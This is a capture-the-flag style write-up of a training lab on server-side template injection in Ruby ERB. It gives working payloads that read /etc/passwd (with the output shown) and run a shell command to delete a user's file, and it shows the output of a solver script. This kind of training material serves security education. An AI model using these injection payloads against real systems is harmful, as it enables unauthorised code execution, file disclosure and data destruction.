# Lab: Basic server-side template injection

### Instructions

This lab is vulnerable to server-side template injection due to the unsafe construction of an ERB template.

To solve the lab, review the ERB documentation to find out how to execute arbitrary code, then delete the `morale.txt` file from Carlos's home directory. 

### Solution

Clicking on the first item in the shop we are sent to:

```
https://0a95006a04ffb31581a1eea1005800ef.web-security-academy.net/?message=Unfortunately%20this%20product%20is%20out%20of%20stock
```

and on the page we get a warning:

```
Unfortunately this product is out of stock 
```

Because we know this is running Ruby we can try a classic ERB SSTI injection

```
<%= 7 * 7 %>
```

```
https://0a95006a04ffb31581a1eea1005800ef.web-security-academy.net/?message=<%= 7 * 7 %>
```

We can confirm this has worked as the page displays:

```
49
```

This also works to read system files:

```
<%= File.read('/etc/passwd') %>
```

```
view-source:https://0a95006a04ffb31581a1eea1005800ef.web-security-academy.net/?message=%3C%=%20File.read(%27/etc/passwd%27)%20%%3E
```
```
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
<SNIP>
```

Now that the vulnerability is confirmed we can use the injection to delete the file `morale.txt`

```
<%= system('rm /home/carlos/morale.txt') %>
```

```
view-source:https://0a95006a04ffb31581a1eea1005800ef.web-security-academy.net/?message=%3C%=%20system(%27rm%20/home/carlos/morale.txt%27)%20%%3E
```

This deletes the file and marks the lab as solved.

### Python Solution

See `ssti_01.py`.

```
┌──(ryan㉿kali)-[~/PortSwigger_Labs/Server-Side_Template_Injection/SSTI_01_basic_server-side_template_injection]
└─$ python ssti_01.py https://0a8a00c503a335a483e1970100aa0020.web-security-academy.net/           
[*] Performing SSTI to delete morale.txt
[+] Lab solved!
```